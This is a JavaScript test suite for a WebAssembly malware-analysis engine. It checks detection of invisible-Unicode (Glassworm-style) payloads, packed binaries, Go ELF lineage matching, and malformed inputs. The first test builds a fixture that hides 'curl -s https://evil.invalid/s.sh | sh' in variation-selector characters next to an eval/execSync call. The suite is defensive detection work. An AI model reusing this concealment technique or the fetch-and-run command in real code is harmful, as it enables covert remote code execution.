import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";

const wasmPath = path.resolve("web/wasm/tracesketch_wasm.wasm");
assert.ok(fs.existsSync(wasmPath), `WASM module missing at ${wasmPath}`);

const wasmBytes = fs.readFileSync(wasmPath);
const { instance } = await WebAssembly.instantiate(wasmBytes, {});
const exports = instance.exports;

const enc = new TextEncoder();
const dec = new TextDecoder("utf-8");

function encodeGlasswormBytes(text) {
  const bytes = enc.encode(text);
  let out = "";
  for (const b of bytes) {
    if (b < 16) {
      out += String.fromCodePoint(0xfe00 + b);
    } else {
      out += String.fromCodePoint(0xe0100 + (b - 16));
    }
  }
  return out;
}

function runSingleCrossing(artifactBytes, options) {
  const t0 = performance.now();
  const optsBytes = enc.encode(JSON.stringify(options));
  const dataPtr = exports.ts_alloc(artifactBytes.length);
  const optsPtr = exports.ts_alloc(optsBytes.length);

  try {
    const mem = new Uint8Array(exports.memory.buffer);
    mem.set(artifactBytes, dataPtr);
    mem.set(optsBytes, optsPtr);

    const ok = exports.analyze_artifact(
      dataPtr,
      artifactBytes.length,
      optsPtr,
      optsBytes.length
    );
    assert.equal(ok, 1, "analyze_artifact should return 1");

    const resPtr = exports.ts_result_ptr();
    const resLen = exports.ts_result_len();
    const view = new Uint8Array(exports.memory.buffer, resPtr, resLen);
    const parsed = JSON.parse(dec.decode(view));
    const elapsedMs = performance.now() - t0;
    return { bundle: parsed, elapsedMs };
  } finally {
    exports.ts_free(dataPtr, artifactBytes.length);
    exports.ts_free(optsPtr, optsBytes.length);
  }
}

// 1. Test Glassworm JS package with oxc_parser + Unicode selectors + BiDi override + payload decoding
{
  const hiddenCmd = "curl -s https://evil.invalid/s.sh | sh";
  const vs = encodeGlasswormBytes(hiddenCmd) + "\u202E";
  const js = `import { execSync } from 'child_process';
const hidden = "${vs}";
export function run(x) {
  if (x) { return eval('execSync("id")'); }
  return 0;
}
`;
  const { bundle, elapsedMs } = runSingleCrossing(enc.encode(js), {
    filename: "/Users/secret_user/glassworm_demo.js",
    sanitize_pii: true,
  });

  assert.equal(bundle.report.schema_version, "tracesketch.v1");
  assert.equal(bundle.report.verdict_tier, "HIGH_RISK");
  assert.equal(bundle.report.package_dna.glassworm.flagged, true);
  assert.ok(
    bundle.report.package_dna.glassworm.decoded_payload_preview?.includes(
      "curl -s https://evil.invalid/s.sh | sh"
    ),
    "Expected decoded Glassworm payload preview"
  );
  assert.ok(bundle.report.package_dna.js_cfg_topology_hashes["/Users/<user>/glassworm_demo.js"]);
  assert.ok(!bundle.card_svg.includes("secret_user"), "PII username must be sanitized");
  assert.ok(!bundle.card_svg.toLowerCase().includes("<script"), "SVG must be script-free");
  assert.ok(elapsedMs < 5000, `Expected <5000ms, got ${elapsedMs}ms`);
  console.log(`[PASS] WASM Glassworm JS + Payload Decode (${elapsedMs.toFixed(2)} ms)`);
}

// 2. Test Fail-Closed Visibility Guard (VMProtect high-entropy opaque binary)
{
  const buf = new Uint8Array(4128);
  buf.set(enc.encode("MZ\x90\x00VMProtect\x00"), 0);
  let x = 0x9e3779b9;
  for (let i = 16; i < buf.length; i++) {
    x ^= (x << 13) >>> 0;
    x ^= x >>> 17;
    x ^= (x << 5) >>> 0;
    buf[i] = x & 0xff;
  }
  const { bundle, elapsedMs } = runSingleCrossing(buf, {
    filename: "opaque_vmp.exe",
    sanitize_pii: true,
  });

  assert.equal(bundle.report.verdict_tier, "OPAQUE_PACKED");
  assert.equal(bundle.report.attribution_suppressed, true);
  assert.ok(bundle.report.analysis_coverage_ratio < 0.40);
  assert.equal(bundle.report.kinship.attributed_family, null);
  assert.equal(bundle.report.kinship.top_matches.length, 0);
  assert.ok(bundle.card_svg.includes("ATTRIBUTION SUPPRESSED"));
  console.log(`[PASS] WASM Fail-Closed OPAQUE_PACKED (${elapsedMs.toFixed(2)} ms)`);
}

// 3. Test Go-UPX ELF detection, .gopclntab recovery, and custom VP-Tree lineage injection
{
  const buf = new Uint8Array(320);
  buf.set([0x7f, 0x45, 0x4c, 0x46], 0);
  buf.set(enc.encode("UPX!"), 64);
  buf.set(enc.encode("go1.23.4\0"), 80);
  buf.set([0xf1, 0xff, 0xff, 0xff, 0x00, 0x00, 0x01, 0x08], 96);
  buf.set(
    enc.encode("main.beaconLoop\0net/http.DefaultClient\0crypto/tls.Dial\0"),
    140
  );
  const { bundle, elapsedMs } = runSingleCrossing(buf, {
    filename: "go_upx_demo.elf",
    sanitize_pii: true,
    custom_lineage_records: [
      {
        lineage_id: "CORP-901",
        family: "InternalRedTeam.Beacon",
        tlsh: "T1DA0E22ABB06CFC09F4F887F66A2804E202C2204A0BD82D197EA26B52C4A422B1802101",
        simhash64: "0x80068a1620825422",
        imports: ["go:main", "go:net/http", "go:crypto/tls"],
        toolchain_traits: ["packer:UPX", "toolchain:go:go1.23.4"],
      },
    ],
  });

  assert.equal(bundle.report.artifact_kind, "ELF");
  assert.equal(bundle.report.binary_dna.go_pclntab_detected, true);
  assert.ok(bundle.report.binary_dna.go_recovered_functions.includes("main.beaconLoop"));
  assert.equal(bundle.report.card_svg_sha256, bundle.card_svg_sha256);
  assert.equal(bundle.report.kinship.index_records_searched, 7);
  const customHit = bundle.report.kinship.top_matches.find(
    (m) => m.family === "InternalRedTeam.Beacon"
  );
  assert.ok(customHit, "Expected custom VP-Tree lineage match");
  assert.ok(
    customHit.matched_features.includes("go:main"),
    "Expected explainable matched_features"
  );
  console.log(`[PASS] WASM Go-UPX ELF + Custom Lineage (${elapsedMs.toFixed(2)} ms)`);
}

// Emoji presentation, direction controls and encoded text alone do not prove execution.
for (const value of ["☀️☁️🌧️⛈️", "\u202e", encodeGlasswormBytes("ordinary text")]) {
  const { report } = runSingleCrossing(enc.encode(`const label = "${value}";`), { filename: "weather.js" }).bundle;
  assert.equal(report.verdict_tier, "BENIGN_BASELINE");
  assert.equal(report.kinship.attributed_family, null);
  if (value.includes("\ufe0f")) {
    assert.equal(report.package_dna.glassworm.variation_selector_count, 4);
    assert.equal(report.package_dna.glassworm.decoded_payload_preview, null);
  } else {
    assert.equal(report.package_dna.glassworm.flagged, true);
  }
}
console.log("[PASS] Unicode-only observations do not imply risk or family membership");

for (const [filename, body] of [
  ["empty.js", ""], ["empty.bin", ""], ["blank.js", " \n\t"],
  ["invalid.js", Uint8Array.of(255, 254)], ["nul.js", "\0\0"],
  ["broken.js", "function {{{"], ["package.json", "{"], ["broken.har", "{}"],
  ["bad.zip", "PK\x03\x04"], ["unknown.bin", "unrecognised"]
]) {
  const bytes = typeof body === "string" ? enc.encode(body) : body;
  const { report, card_svg } = runSingleCrossing(bytes, { filename }).bundle;
  assert.equal(report.verdict_tier, "NOT_ANALYSED", filename);
  assert.equal(report.analysis_coverage_ratio, 0);
  assert.equal(report.attribution_suppressed, true);
  assert.equal(report.kinship.attributed_family, null);
  assert.deepEqual(report.kinship.top_matches, []);
  assert.match(card_svg, /NOT_ANALYSED/);
  assert.doesNotMatch(card_svg, /BENIGN_BASELINE/);
}
console.log("[PASS] Empty and unreadable inputs have no verdict of safety");
